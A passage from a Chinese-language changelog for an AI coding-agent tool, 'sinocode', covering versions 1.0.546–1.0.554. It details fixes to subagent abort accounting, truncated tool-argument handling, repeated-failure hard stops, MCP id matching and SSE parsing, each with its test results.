- **测试与 harness 把合成用量写进真实账本（中）**：v1.0.392 的 `#[cfg(test)]` 隔离只对
  sinocode-core 自己的单测为真，把 core 当依赖链接的 `sinocode-evals` ScriptedProvider、
  CLI 脚本化 TUI provider 一律漏过（Windows 上临时 HOME 也重定向不掉）。补上对所有构建
  生效的 `SINOCODE_USAGE_DISABLE` 开关与合成哨兵模型过滤：实测当日 1,655 行里 795 行
  （48%）是 `scripted-model`。

### 质量门

- 新增/扩充 5 组定向回归用例（延迟工具空参整批失败化、`edits` 字符串归一、后台轮询
  豁免与收口、折叠摘要失效 id 过滤、活跃工具 `{}` 与写入类不豁免的反向边界）。
- `cargo test --workspace --lib --bins`：**4,207 passed / 0 failed**；
  `cargo clippy --workspace --all-targets`：0 error（存量 warning 不阻断）；
  本次改动 8 个 .rs 文件 `rustfmt --edition 2021 --check` 全部干净（全仓仍有 3 处历史
  格式噪音，位于未改动文件，不阻断）。
- 全仓 `-D warnings` 级 clippy 仍被 `sinocode-models` / `sinocode-plugins` /
  `sinocode-core` 的既有告警阻断，已在干净树上 stash 复现确认与本次改动无关，未顺手改动
  无关文件。
- **续批并入后复跑（发布前最终门）**：`cargo test --workspace` **4,387 passed / 0 failed**；
  本轮 9 个改动文件（含并发会话已提交的 `19fcd263` / `34b89740` 涉及文件）逐个
  `rustfmt --edition 2021 --check` 全部 exit 0，`cargo clippy --workspace --all-targets`
  对这些文件 0 诊断。续批新增 5 条回归用例（中止文案纯函数、批墙钟端到端「已收口 0」、
  错误文案不构成限流证据、provider 前缀被剥、中断路径账本），其中 3 条经 mutation 复跑
  证明可承重。
- **续批已知不做**：Fork 路径没有自动化测试（要真起 `sinocode subagent-worker` 子进程，
  生产默认 `SubagentExecutionMode::Inline`）；`chat_stream_for_model` 本身仍不解析
  `provider/` 前缀，本轮只在子代理入口规避，彻底修法是让流式路由复用
  `explicit_provider_prefix`——那会波及父会话链路，另批处理。

---

## [1.0.554] — 2026-11-06

本版是**子代理中断路径账本修复批次**：推理超时/重试失败等中断场景此前走 `Err` 返回，
已完成轮次的迭代数、token、落盘文件随 `CoreError` 一起蒸发，`execute` 只能填 0，
父代理于是看到「✅ 0 成功 … 迭代 0 轮 / Token 0」而判定子代理什么都没做、整批重做，
白烧一遍已经花掉的成本（2026-11-06 15:00 会话实证：明明跑了 5 轮却被当成空转）。

### 修复

- **子代理中断路径带回真实账本（中）**：`SubagentRunOutcome` 新增 `abort_reason: Option<String>`
  字段，中断路径不再走 `Err`，而是返回 `Ok(SubagentRunOutcome { abort_reason: Some(...) })`，
  把已完成轮次的 `iterations` / `input_tokens` / `output_tokens` / `files_written` /
  `write_failures` 一并带回。`execute` 在 `abort_reason` 分支组装 `success: false` 的
  `SubagentResult`，父代理看到的是「❌ 失败 … 迭代 5 轮 / Token 12,345 / 落盘 2 个文件」，
  可据真实账本决定重试范围或亲自接手，而不是无差别整批重做。
  - 新增 `aborted_outcome` helper（`impl_loop.rs:34`），Fork 与 Inline 两条路径共用，
    口径不许分叉。
  - Fork 模式的取消/超时、Inline 模式的单次推理超时与重试后仍错，三处中断点全部改走
    `aborted_outcome`；Inline 正常收尾/触顶/空响应三条成功路径显式置 `abort_reason: None`，
    避免误判。
  - 三处均为最小变更，未改动相邻代码、未新增功能或抽象。

### 质量门

- `cargo build -p sinocode-core`：**0 error**
- `cargo test --workspace --lib --bins`：见下方实测（后台全量重跑中）

---

## [1.0.553] — 2026-11-06

本版是**第二轮全面审计后的确认性 bug 修复批次**：上一轮（1.0.552）声称已修的两处高危 bug
经逐行复核发现**未真正落地**，本轮修正并补跑全量测试；同时修复审计新发现的一处笔误。

### 修复

- **MCP 字符串 id 响应仍被丢弃（上一轮漏改，高危）**：`crates/sinocode-tools/src/mcp/mod.rs`
  的 `jsonrpc_id_matches` 只在错误分支（:1044）被调用，**响应匹配主路径 :977 仍用
  `response.get("id").and_then(|v| v.as_u64())`**。服务器返回 `{"id":"5","result":...}`
  时 `as_u64()` 为 None，本请求自己的响应被当成「别人的」丢进 `early_responses`，
  请求空耗到 300s 超时或报「服务器可能异常」。修复：主路径改用 `jsonrpc_id_matches`，
  `other_id` 取值同步兼容数字/字符串两种形态（`as_u64().or_else(as_str().parse())`）。
  上一轮的 `stash.insert` 因类型不匹配编译失败，正是主路径漏改的佐证。

- **Fork 模式超时消息括号笔误（中）**：`crates/sinocode-core/src/subagent/impl_loop.rs:131`
  的 `format!("子代理 [{}] 执行超时（{:?})", ...)` 多了一个右括号，是上一轮
  改 stdout/stderr 并发读取时顺手引入的。虽不阻断逻辑（Rust 编译期报错会拦下），
  但一旦被其它路径绕过就是错消息。已改为对称的 `（{:?}）`。

### 质量门

- `cargo check --workspace`：**0 error**
- `cargo test`（逐 crate，含 `--lib`/全量两种目标形态）：
  - `sinocode-tools` **658 passed / 0 failed / 1 ignored**
  - `sinocode-core` **2349 passed / 0 failed**
  - `sinocode-models` **370 passed / 0 failed**
  - `sinocode-sandbox` **92 passed / 0 failed**
  - `sinocode-server` **37 passed / 0 failed**
  - `sinocode-cli` **366 passed / 0 failed**
  - `sinocode-plugins` **253 passed / 0 failed**
  - `sinocode-evals` **0 passed / 0 failed**（无测试）
  - `sinocode-gui` **0 passed / 0 failed**（无测试）
- 两处均为最小变更，未改动相邻代码、未新增功能或抽象。

---

## [1.0.552] — 2026-11-06

本版是**全面代码审查后的确认性 bug 修复批次**：逐模块核查全项目后，只对「能定位到具体触发条件与调用链、确有错误后果」的候选落地修复，其余疑似项一律不改动，避免把猜测当成 bug 顺带重构。最终确认并修复 2 个真实 bug（完整登记见 `test_logs/bugs.md`）。

### 修复

- **`edit_file` 最接近位置诊断的越界 panic（高危）**：`executor/write_edit.rs` 的 `nearest_mismatch_hint` 用锚点投票对齐窗口，但只保证 `best_i = i - j`（某对 trim 相等行的偏移），从未校验 `best_i + n <= file_lines.len()`。当 `old_str` 首行恰好 trim 等于文件尾部某行、其余行不匹配时，`best_i` 会落在靠近文件末尾处，预览/差异循环访问 `file_lines[best_i + j]` 越界 panic，整个 `edit_file` 工具挂掉。修复：把 `best_i` 钳到「窗口完整落在文件内」的最大合法起点（`best_i.min(file_lines.len().saturating_sub(n))`），不改变命中逻辑，只消除越界。
- **GUI 优化提示词命令带 `provider/` 前缀直发 API 致 404（高危）**：`commands/chat.rs` 的 `optimize_prompt` 从 `cfg.available_models[0]` 或 `cfg.default_model` 取模型名后直接发给 API；`default_model` 存的是设置页/聊天框的选中值（形如 `provider/model`），而 openai 兼容 transport 不剥前缀，带前缀直发会被网关判成未知模型。修复：取到选中值后经 `ModelRouter::api_model_name` 归一化成裸模型名，与 `chat` 命令、健康检查共用同一前缀归一化口径。

### 质量门

- `cargo test --workspace --lib`：**3,791 passed / 0 failed / 1 ignored**；`cargo check --package sinocode-tools --package sinocode-gui` 通过；两个改动文件 rustfmt 通过。
- 两处均为最小变更，未改动相邻代码、未新增功能或抽象。

---

## [1.0.551] — 2026-11-06

本版完成三界面生效面核查后的**盲区补齐**（`performance-analysis.md` §10）：对 1.0.549/1.0.550 的每项优化按真实调用链核查 GUI/TUI/REPL/Server 四前端的实际生效面（GUI/REPL 走 core AgentLoop，TUI 与 Server 各自手写循环），把「本可受益却没走到」的盲区逐项落地。

### 修复

- **Server 请求不带工具定义（本次核心）**：`handlers/chat.rs` 的 `ChatRequest` 从不带 `with_tools`——模型看不到任何工具 schema 就不会产出 `tool_calls`，`executor.execute` 的工具循环实际不可达，Server 一直退化为纯问答。新增 `build_model_tools`：对齐 core AgentLoop 口径，`registry.visible_to_llm()`（过滤 `hidden_from_llm` 废弃工具 + 缓存友好排序，tools 数组顺序稳定是 DeepSeek 等协议前缀缓存的前提）→ `convert::tool_to_definition` → `Arc` 共享；请求侧加 `supports_tools` 门控（与 TUI/AgentLoop 同口径）。注意 default registry 下 `visible_to_llm` 只含 5 个非延迟工具（web_fetch/list_directory/script 等是延迟工具，刻意不占每轮上下文），测试首版误判被真实输出纠正。
- **Server 完全没有上下文压缩**：新增 `compact_context_if_needed`（core `ContextManager::compact` 规则压缩 + `enforce_context_ceiling` 确定性天花板，B3 增量 token 表），推理循环每轮检查（首轮即查——会话历史可能已超阈），messages 不再只增不减直至撞模型上下文上限。
- **REPL `/model` 切换后丢失项目指令（真实功能回归）**：`rebuild_agent_loop` 重建 AgentLoop 后从不调 `set_project_root`，新引擎丢失 AGENTS.md 项目指令、任务树与技术栈检测。已在重建时补调（进程级 project_context_cache 命中时只 stat 不重读盘）。

### 盲区补齐（TUI）

- **压缩后确定性天花板**：TUI 规则压缩不走 `finalize_llm_compaction`，从不触发 `enforce_context_ceiling`（唯一生产调用点在 core LLM 压缩收尾）。compact 块后补一次；归档计算保持在 ceiling 之前——`compacted_away_prefix` 靠尾部逐字比对，ceiling 截断会让比对提前断开、误归档仍保留的消息。ceiling 各级保护 system 消息（TUI `messages[0]` 即系统提示）。
- **项目指令走进程级缓存**：`build_tui_system_prompt` 此前直调未缓存的 `load_project_instructions`，改走新增公开 API `load_project_instructions_cached`（与 GUI/REPL 的 `set_project_root` 共用同一份快照与显式 reload 钩子）。
- **工具表 Arc 共享**：`run_agent_loop` 此前每轮迭代 `with_tools(tools.clone())` 深拷贝整表（S6 同款盲区），改为循环外 `Arc::new` + 每轮 O(1) 引用克隆。

### 基础设施

- core 新增 `post_compaction_ceiling_tokens`（阈值 × 60%、下限 2000，与 `finalize_llm_compaction` 的 `recent_ceiling` 同口径但不扣 system/summary——供整段 messages 兜底使用，system 在 ceiling 各级受保护）；canonical loader 迁入 `project_context_cache`（loader 必须唯一且全量加载，防部分快照写缓存后到者拿不到字段）。

### 质量门

- 全量 `cargo test --workspace --lib --bins`：**4,197 passed / 0 failed**（较 1.0.550 基线 +7：server 压缩 2 + 工具清单 3 + 缓存 wrapper 1 + ceiling 公式 1）；`cargo check --workspace --all-targets` 干净；clippy `-D warnings` 触及文件零告警；体积棘轮 646 文件 / 0 超限。
- server 单测两处被真实输出纠正：压缩测试首版构造了孤立 tool 历史（ceiling 只在 drain 循环中顺带降级孤儿，真实历史本就配对良好）；工具清单测试首版误把延迟工具当预期。

---

## [1.0.550] — 2026-11-05

本版是**跨模块/生命周期改造批次**：把上一版点出的 4 项刻意递延项逐项落地，并顺带收口「Pi 代码地图」的历史遗留。与 1.0.549 一样，全部以 Pi 实证为准绳——核查后发现清单里 3 项的字面做法与 Pi 的实际设计相反，因此按「Pi 怎么做 + 本项目是否已有等价实现」修正了口径，而不是照单实现。完整论证见 `docs/code-map-decision-2026-11-05.md` 与 `performance-analysis.md` §9。

### 三项口径修正（本批最重要的结论）

- **per-message token 记忆化（阶段 3）**：Pi **没有** per-message 缓存字段，`packages/ai/src/utils/estimate.ts:97-112` 用的是「最近一条 assistant 的真实 `usage` 作锚点 + 只估算尾部消息」，`compaction.ts:227-262` 在 `context_edit`/`compaction` 后丢弃锚点回退全扫。本项目 `ContextTokenAnchor` 已是同一套口径，`performance-analysis.md:206-207` 早已决策不实施 S7；且 `observe_actual_tokens` 每次推理都会改全局校准因子，缓存的终值下一轮即失效，`step_prompt.rs:669-673` 每轮还会重建整个消息向量。**因此不往 `ChatMessage` 加字段**，改为把「按消息记账」限制在 `enforce_context_ceiling` 单次调用内部。
- **`set_project_root` 文件监听缓存**：Pi **明确不 watch** 指令文件——`resource-loader.ts:678-687` 只在启动/显式 `reload()` 重读，`system-prompt.ts:216-228` 的 `diffSystemPromptSections` 保证 system prompt 内容未变时不再往 transcript 追加系统消息。而 GUI 每条消息都新建 `AgentLoop`（`chat.rs:341`），缓存放 AgentLoop 内必然冷启动；`instructions.rs` 的 `@path` 导入还可以是项目根之外的绝对路径。因此改为**进程级快照 + 显式 reload + 幂等**，不新增 watcher。
- **Pi 的 code map 功能**：全仓穷举核查后确认 **Pi 根本没有此特性**（无 `/map` 命令、无 tree-sitter/LSP/ctags/符号索引、无注入系统提示的结构概览；`README.md:19` 明说这类特性交给扩展）。`/tree` 是会话树、`apps/p2` 的 `FileIndex` 是另一个 app 的文件名补全，都不是代码地图。本项目 v1.0.455 也**刻意撤回**了静态 `repo_map` 注入（前缀缓存击穿 + 快照不可追问）。因此**不重新实现索引**，而是让遗留的 GUI 死桩真正可用。

### 落地改动

- **B1 · server SSE `Arc` 扇出**（`sinocode-server`）：新增 `SharedSseEvent`——事件体在 `new()` 里**唯一一次**序列化，之后用 `Arc` 引用分发；环形缓冲、所有 attachment、Last-Event-ID 回放从「N+2 次深拷贝大 String」降为 O(1) `Arc::clone()`；附件信封改为在共享 JSON 文本上拼接 `seq`/`attachment_id`，不再把事件重建为 `serde_json::Value` 树。对照 Pi `agent.ts:619-621` 的事件按引用扇出。
- **B2 · `html_to_markdown` 单遍 tokenizer**（`sinocode-tools`）：以 index-based scanner + 标签栈 + 就地实体解码 + 跳过块深度计数，替代旧版 18 道有序 `replace_all` 全串扫描（每道都重新分配整段字符串，h/a/li/blockquote 的捕获片段还递归调用 `html_to_text`）。对照 Pi `utils/syntax-highlight.ts:148-205` 的 index + 作用域栈结构；1MB 页面约 20 次全量拷贝收敛为 O(输入长度)。输出契约由既有 15 项断言守护。
- **B3 · 阶段 3 重定义**（`sinocode-core/context`）：新增 `estimate_one_message_tokens` 作为唯一计数口径，`estimate_messages_tokens` 委托于它；`enforce_context_ceiling` 维护一张与 messages 平行的 token 表，改写/丢弃消息时只更新那一条并同步 total，把该函数最多 6+ 次全量词法扫描降为 **1 次建表 + O(改变量) 增量**。缓存作用域严格限于本次调用，不跨轮、不受校准漂移影响、不进 `ChatMessage`。
- **B4 · `set_project_root` 幂等 + 跨消息缓存**（`sinocode-core`）：新增 `context/project_context_cache.rs`——进程级 `OnceLock<Mutex<HashMap<PathBuf, Snapshot>>>`，签名覆盖可发现的指令文件与扩展清单的 `(len, mtime)`，命中时只 stat 不重读；失效挂到既有 `config_reload_listeners`（Pi 的显式 `/reload` 口径）。`AgentLoop` 增加 `project_context_applied` 幂等快路径，避免 CLI 长生命周期循环里 `add_project_instructions`/`add_system_prompt` 重复 append 与重复累加 budget。**`TaskTree` 刻意不缓存**（跨消息持久化进度 + `from_markdown` 注入 `Utc::now()`）。外部 `@import` / Glob 资源的变更依赖显式 invalidate，已写入模块头已知边界。
- **B5 · code map 收口**（GUI + 文档）：新增按需 `search_symbols`（`commands/fs.rs`）——现场遍历项目源码、有界（2000 文件 / 256KB / 200 结果）、轻量定义式识别 Rust/TS-JS/Python/Go 等声明、**不预建索引、不缓存、不注入系统提示**，修好 `SymbolSearch.tsx` 与 ChatPanel `@symbol:` 两处调已删除后端的死桩。订正 `DEVELOPMENT.md`（移除不存在的 `sinocode-codegraph/` crate，补 Pi 对照说明）、`Cargo.toml` SQLite 注释、`fs_watch.rs` 模块头（`repo_map_invalidated` 事件名作为前端 wire 契约保留，但明确当前无索引可失效）。

### 文档与记录

- 新增 `docs/code-map-decision-2026-11-05.md`：Pi 侧零命中的复现命令、本项目 v1.0.384→455 的撤回时间线、本次「补齐」的口径、刻意不做清单。
- `performance-analysis.md` §9：三项口径修正、5 批落地项、最终验证、两处真实回归教训。

### 质量门

- 全量 `cargo test --workspace --lib --bins`：**4,190 passed / 0 failed**（1 ignored），较 1.0.549 基线净增 16 个门禁用例；`cargo check --workspace --all-targets` 0 error / 0 unused warning；`cd gui && npx tsc --noEmit` EXIT=0。
- clippy 触及文件零告警（`-D warnings`，仅放行 HEAD 既有 lint）；本批 17 个 `.rs` 全部 `rustfmt --check` 干净；体积棘轮 645 文件 / 13 预警 / 0 超限。
- 新增门禁：server 信封转义 2、html scanner 6、ceiling 全量数值等价性 1、项目上下文缓存 4、`set_project_root` 幂等 1、符号搜索 3。
- **两处真实回归均由门禁抓出并修复**：`parse_definition` 首版只剥一个修饰符导致 `export async function` 漏识别、`TSX` 大小写漏判；heredoc 写入把 Rust 字符字面量 `'\\'` 压成 `'\'` 导致编译失败。

---

## [1.0.549] — 2026-11-05

本版把性能优化从「agent loop 单步 CPU」推到**全链路**：对照 Pi 逐环节核查「用户输入 → 执行 → 交付」后，收敛了 5 类「每帧 / 每事件 / 每 2 秒」的重复工作。改动集中在 CLI TUI、5 个 SSE provider、工具输出裁剪与 GUI 会话持久化，全部带等价性门禁。

### 背景

既有 `performance-analysis.md` 的 S1–S6 已把单步 CPU 压到 O(尾部)，但真实链路里仍有四处结构性浪费：GUI 每 2 秒无条件重写整个会话文件（含 `load()` 全量反序列化、两次全历史 clone、`serde_json::to_string`、`.bak` 拷贝、`sync_all`、JSONL 逐消息重序列化）；TUI 每帧为求一个长度把每条消息正文整段克隆成 `String`；SSE 每事件 `to_string()` + `drain(..)` 把剩余缓冲区 memmove 一遍；`line_is_error_bearing` 对大日志每行 `to_lowercase()` 分配。Pi 侧对应的是单一可变 transcript + 引用传递 + 每条 `message_end` 一行 JSONL 追加 + 增量式流式解析，这是本批的对照基准。

### 优化

- **GUI 周期快照脏门控**（`gui/src-tauri/src/persistence.rs`、`commands/chat.rs`）：`RunSaveGuard` 增加 `dirty_version/saved_version` 原子版本号。可持久化事件到达时 `mark_dirty()`；`save_interval.tick()` 无变更直接跳过，不再触发整文件 load/序列化/fsync/镜像重写；`mark_saved()` 仅在写入成功后推进水位。首轮显式置脏保证首次快照不丢，**崩溃恢复语义不变**（变更仍 ≤2s 落盘），最终 `Completed` 保存路径不受影响。
- **收集侧事件过滤**（`commands/chat.rs`）：持久化 Vec 改用 `should_persist()` 单一判据，`Token`/`CommandOutput`/`RuleTriggered`/`StreamKeepalive`/`SubagentStep` 不再每事件 `clone()` 进内存；实时 emit 路径不变。与 `clean_persist_events` 同源，消除两处口径漂移。
- **TUI 零分配签名**（`crates/sinocode-cli/src/tui.rs`、`tui/chat_doc.rs`）：`messages_signature` / `archived_key` 从 `as_text().len()` 换 `text_len()`；新增 `queue_signature()`（锁内 fold）与 `with_queue()`（渲染只读借用）替代 `queue_snapshot()` 的整 Vec 克隆；`build_live` 渲染改 `as_text_cow()`。
- **SSE 游标分帧**（`crates/sinocode-models/src/provider/transport.rs` 及 5 个 provider）：新增 `SseBuffer`（累积文本 + 跨读 UTF-8 残字节 + 消费游标）。`take_event()` 只推进游标、越过 64KB 阈值才压紧一次，消除每事件 `drain(..)` 的整段 memmove；`push_bytes()` 用 `Cow` 解码、无 CRLF 时零额外拷贝。OpenAI / Anthropic / Gemini / Bedrock / Wenxin 统一接入，旧 `push_sse_bytes` 降级为 `cfg(test)` 解码语义回归基准。
- **工具输出裁剪零分配关键词匹配**（`crates/sinocode-tools/src/executor/args_truncate.rs`）：`line_is_error_bearing` 从 `line.to_lowercase()` 改为 `windows(needle.len()).any(eq_ignore_ascii_case)`，10MB 构建日志下省去约 20 万次小分配。

### 质量门与回归

- 新增 10 个门禁用例：SSE 多事件保序 / 跨读多字节与 CRLF / 残事件 / 压紧不丢 / 非法字节；TUI 签名 `text_len()` 与 `as_text().len()` 等价（含多模态 Blocks）；关键词匹配逐例对照旧实现；脏门控水位语义。
- 全量 `cargo test --workspace --lib --bins`：**4,174 passed / 0 failed**（1 ignored）；`cargo check --workspace --all-targets` 0 error / 0 unused warning；`cargo fmt --all --check` 本批 13 文件全净；体积棘轮 645 文件 / 13 预警 / 0 超限。
- **一处真实回归**：关键词匹配首版用 `haystack[..=len-needle.len()].windows(len)`，精确匹配时切片不足一个窗口导致漏判，被全量 suite 抓出后改为对完整 `haystack` 取 `windows()`；等价性用例是本批的主要防线。
- 实施记录见 `performance-analysis.md` §8。

### 顺带

- 文件体积棘轮（`scripts/check-file-sizes.ps1`、`scripts/file-size-baseline.json`）：测试文件统一适用 `test_max_lines`（8000），不再进棘轮基线，避免登记后把上限压回当前行数。

---

## [1.0.548] — 2026-11-05

1.0.547 掐掉了「截断参数被 salvage 成残缺对象」这一半根因；本次收尾另一半——**同一坏调用原样重发时，循环里没有任何一道防线会拦它**——并修掉 00:55 之后新窗口实测到的 `run_command` 被提前移交后台。

### 背景（会话实证 `session_202611042048359350000`）

同一 GUI 会话的 21:02–22:25 段，`write_file` 缺 `content` 被**逐字相同**地重发 49 次，报错始终是 `参数验证失败: … "content" is a required property`。事后复盘：三道既有防线全部静默。① `consecutive_tool_failures`（Mistake Limits，上限 5）只在**不可恢复**错误上累加，而参数错误按 `ToolErrorClass::is_recoverable()` 归为可恢复，全程为 0；② 按归一化目标计数的 `consecutive_failed_key` 理论上能数到 49，但它**任一工具成功即归零**，模型每轮穿插一次 `read_file` 就把它清零，换策略提示实测 0 次触发（grep 会话 JSONL 证实）；③ 执行器 Doom Loop 依赖 `recent_tool_signatures` 窗口，只读工具的签名与写入不同批次交错，同样没拦住。结论：缺一条**只认「逐字相同的失败」、且不看穿插成功**的计数。

00:55–01:04 的新窗口只剩 2 次失败，其中 `run_command` 那次是模型显式传 `timeout_ms: 900000` 跑 `cargo test`，却在 180 秒处被 `MAX_FOREGROUND_WALL` 兜底判定为「长驻进程」移交后台，模型只能再加 3 次调用去轮询后台日志——兜底反向架空了明确表达的超时意图。

### 修复

- **无进展空转硬停**（`crates/sinocode-core/src/agent/mod.rs`、`async_tools/impl_finalize.rs`）：新增 `IdenticalFailureStreak`（`target` = 工具名 + 参数 `fnv1a64`，`err` = 报错 `fnv1a64`，两者同时相同才累加；`#[serde(default)]` 挂进 `AgentLoopState::identical_failure`，旧会话 JSON 可直接恢复）。`record_tool_outcome` 每次失败返回当前连发次数：第 `IDENTICAL_FAILURE_HINT_AT`(2) 次注入一次性系统提示（明确「原样重发不会补回缺失参数」），第 `IDENTICAL_FAILURE_HARD_STOP`(5) 次由扩展后的 `tool_failure_limit_reached()` 终止本轮。刻意**不**把重发计入 `consecutive_tool_failures`：那个计数被任何成功归零，借它当闸门恰好复现②的失效。`clear_identical_failure_on_success` 只在**同工具 + 同参数**成功时清零，其它工具的成功不替坏调用洗白。
- **终止提示按原因措辞**（`async_tools/impl_finalize.rs`）：空转停止说「同一个调用已连续失败 N 次，原样重发无效」，而非沿用「请检查参数、权限或环境配置后重试」——后者会把模型推向「换个环境再重发一次」。
- **判停是边沿事件，不是电平事件**（`async_tools/impl_finalize.rs`、`tool_execution.rs`、`async_tools/impl_step.rs`）：空转计数刻意跨轮保持（模型换个批次重发同一个坏调用应立刻再被判停），代价是它不能当电平用——否则判停之后每一个健康批次都会被误判。三处收口：① GUI/CLI 的每调用检查改为只在**这次调用失败**后询问（`!success &&`），否则判停后穿插的一次 `read_file` 成功会重复推同一条终止提示、并把成功当成停止信号；② 层循环守护除 `consecutive_tool_failures` 外只看**本批新增**的重发（进层循环前取 `stall_baseline`，比它高才说明这批已判过停），否则一次判停会永久跳过此后所有批次的每一层；③ 同批次内已判停时，后续层一并跳过。
- **显式 `timeout_ms` 优先于前台兜底**（`crates/sinocode-tools/src/executor/run_command.rs`）：新增 `foreground_wall_cap(user_timeout) = max(180s, 显式 timeout)`，与既有非流式路径 `NON_STREAMING_MIN_TIMEOUT_SECS` 的「只抬默认值、不动显式值」口径对齐；不传超时时兜底仍是 180 秒，持续输出的长命令不会因此多占住 agent。两条判定的顺序与文案同步纠正：空闲看门狗（连续无输出）与前台总时长（跑够但未退出）此前互换，日志把持续输出的命令误记为「连续 N 秒无任何输出」。两条路径到点都只移交后台、不终止进程，放大上限不产生进程泄漏。

### 测试

- `agent/tests/part2.rs`：`test_identical_failure_streak_signature_rules`（同签名累加 / 换报错或换参数重置 / 其它工具成功不清零 / 同工具同参数成功清零）、`test_identical_failure_streak_backwards_compatible_deserialization`（旧会话缺字段回落默认值）、`test_identical_bad_args_repeats_hit_mistake_limit`（每轮穿插一次 `read_file` 成功，复刻 49 连发的真实节奏：同签名计数照累加、`consecutive_tool_failures` 恒为 0、断路器不计、提示只注入一次、第 5 次 `FinalizeOutcome::LimitReached`，并断言穿插的成功调用必须返回 `Continue` 而不被判停接管）。
- `executor/tests/part2.rs`：`test_foreground_wall_cap_honors_explicit_timeout`（不传 → 180s；传 60s → 仍 180s；传 900s → 900s）。

### 同批连带发布（1.0.547 之后已提交、未单独发版的内容）

- **聚合网关的 SSE 单事件多 `data:` 行不再丢包**（`crates/sinocode-models/src/provider/transport.rs`、`anthropic.rs`、`bedrock.rs`、`gemini.rs`、`wenxin.rs`）：这四个 provider 此前各自 `strip_prefix("data: ")` 且一个事件只取一行（标量覆盖或首次命中即 `return`），聚合网关把多条事件塞进同一个 `\n\n` 块时会静默丢掉前面的文本与工具参数。现抽出统一的 `sse_data_payloads` / 按 `event:` 切组的取包函数，与 `OpenAiSseStream::parse_event_payloads` 同口径，顺序与配对都不丢（`provider/tests.rs` +356 行回归用例）。
- **单步上下文开销削减**（`crates/sinocode-core/src/token_counter.rs`、`context/mod.rs`、`context/digest.rs`、`agent/step_prompt.rs`、`crates/sinocode-models/src/types.rs`）：`count_tokens` 改 UTF-8 字节游走（ASCII 约 2.3x）并把缓存容量 256→1024；`MessageContent` 新增 `as_text_cow` / `text_len`，估算、指纹与微压缩不再逐消息克隆整段文本；压缩管线 `compact_pipeline` 的历史快照克隆下沉到 65% 阈值分支，并新增 `estimate_hint` 复用调用方已算出的 usage 锚点，避免每步再全量词法扫一遍历史；`resolve_tool_name` 加精确命中快路径。`ChatRequest.tools` 与 `AgentLoop.locked_tools` 改为 `Option<Arc<Vec<ToolDefinition>>>`（`serde` 开 `rc` feature），每步不再 2–3 次整表克隆——MCP 场景工具表可达数十 KB。附带实施记录与不实施决策见 `performance-analysis.md`。

### 验证与连带说明

本轮发布物 = `master` 上 `v1.0.547` 之后的全部已提交内容（4 个提交：SSE 丢包修复、上下文开销削减、本次空转/`run_command` 修复、工具定义 Arc 共享）。发布时工作树干净，改动均已各自提交，不存在未提交的在途代码混入。

验证：改动 `.rs` 逐文件 `rustfmt --check` 干净；`cargo clippy --workspace --all-targets` 0 error；`cargo test --workspace --lib --bins` 全绿（含新增的 4 个用例）。

## [1.0.547] — 2026-11-04

发布 1.0.546 后的根因修复：流式工具参数被截断后，不再被「补全」成合法却缺参的残缺对象，改为整批失败化并给模型精确回执，打断无限重试死循环。对标 Pi `parseToolCallArguments`（`packages/ai/src/utils/json-parse.ts:106`）与 `agent-loop.ts` 对 `stopReason=length` 的整批处理。

### 背景（会话实证 `session_202611042048359350000`）

20:48 GUI 会话（provider=magpie/auto/hy4free）中，模型试图把整篇 `performance-analysis.md` 塞进 `write_file` 的 `content`：495 次工具调用里 64 次真实失败——`write_file` 缺 `content` 47 次（arguments 恒为 60 字节 `{"file_path": "D:/develop/sinocode/performance-analysis.md"}`）、`edit_file` 缺 `new_str` 13 次、`read_file` 路径不存在 2 次、`run_command` 缺 `command` 2 次。小内容能成功、大内容必失败，失败与成功间隔 0 秒（排除网络超时）。根因是流式 `delta.function.arguments` 在传大 `content`/`new_str` 时中途被截断，累积串停在半截 JSON；`repair_json_arguments`（补 `}`）与 `try_fix_truncated_json`（逐字符回退+补括号）把截断串救成**语法合法但语义残缺**的对象，躲过 `arg_diags`、`filter_truncated_tool_calls`、空参守卫与执行器 `from_str`，一路执行才报 `"content" is a required property`，模型据此原样重发同一组坏参数 47 次。旧版 1.0.541 只改了报错文案（提示词层面）故复发。

### 修复

- **完整性判定与协议清洗拆分**（`crates/sinocode-models/src/types.rs`）：新增 `check_finished_tool_arguments`——一次工具调用结束后参数文本必须**原样**是完整合法的 JSON 对象，空串 / 非对象 / 非法 JSON 一律判为截断；`repair_json_arguments` 只负责历史/请求侧的协议清洗，对截断或非法 JSON 不再补 `}` 伪造残缺对象，统一归一为 `{}`（合法可回放、会被现有空参守卫拦下）。
- **拒绝 salvage 截断参数**（`crates/sinocode-core/src/agent/mod.rs`）：`try_fix_truncated_json` 只保留「原样合法 JSON」与 `"key"::` 双冒号笔误两类不丢数据的修复，截断一律返回 `None`；删除 `complete_json_brackets`，新增统一的 `truncated_tool_arguments_message`（明确告诉模型「是数据没传完、不是漏传参数、拆小调用重发、别原样重发」）。
- **流式收尾完整性闸门**（`crates/sinocode-core/src/agent/stream_inference.rs`、`crates/sinocode-models/src/overflow_detect.rs`）：`collect_stream` 收尾逐调用检查参数文本，任一非原样完整合法 JSON（且工具带参数、或文本以 `{`/`[` 开头）即把 `finish_reason` 覆盖为新哨兵 `tool_arguments_truncated`（登记进 `TRUNCATED_FINISH_REASONS`，5→6），复用 `step_decide` 的整批失败化分支，同批调用一个都不执行。
- **精确失败反馈**（`crates/sinocode-core/src/agent/step_decide.rs`、`async_tools/impl_step.rs`）：整批失败化分支针对该哨兵给出与「输出长度上限」不同的归因；串行/并发执行分支的 parse-failure 回执改用统一 fail-fast 文案，避免模型拿 `"content" is a required property` 反复原样重试。
- **测试**：`agent/tests/part1.rs` 的 `try_fix_truncated_json_*` 改判为拒绝截断；`agent/tests/part2.rs` 新增 `test_collect_stream_marks_truncated_tool_arguments_as_batch_fail`（真实事故形态 / 完整参数不误伤 / 多片段拼接不误伤三例），并改写 `test_try_fix_truncated_json_multibyte_no_panic`；`models/types.rs` 新增 `test_check_finished_tool_arguments` 与 `repair_json_arguments` 截断归一断言。

验证：`cargo check --workspace` 通过；`cargo test -p sinocode-models --lib` 347 项通过；`cargo test -p sinocode-core --lib` 2337 项通过；8 个改动文件 `rustfmt --check` 干净，clippy 无新增告警。

## [1.0.546] — 2026-11-04

发布 1.0.545 后的修正：TUI 聊天文档分段缓存，图片读取的路径纠错回退，以及 `/ambient` 启动参数误把子命令当成目标。

### 改进

- **TUI 聊天文档分段缓存**（`crates/sinocode-cli/src/tui/chat_doc.rs`、`tui.rs`、`render.rs`、`selection.rs`）：把展示序列拆成「压缩归档段 + 实时历史段」分别构建与缓存，流式 token 只重建实时段，归档段仅在压缩时重算；工具卡片按展示消息下标挂靠，滚动与选区同步基于缓存行，减少长会话每 token 全量重排的开销。

### 修复

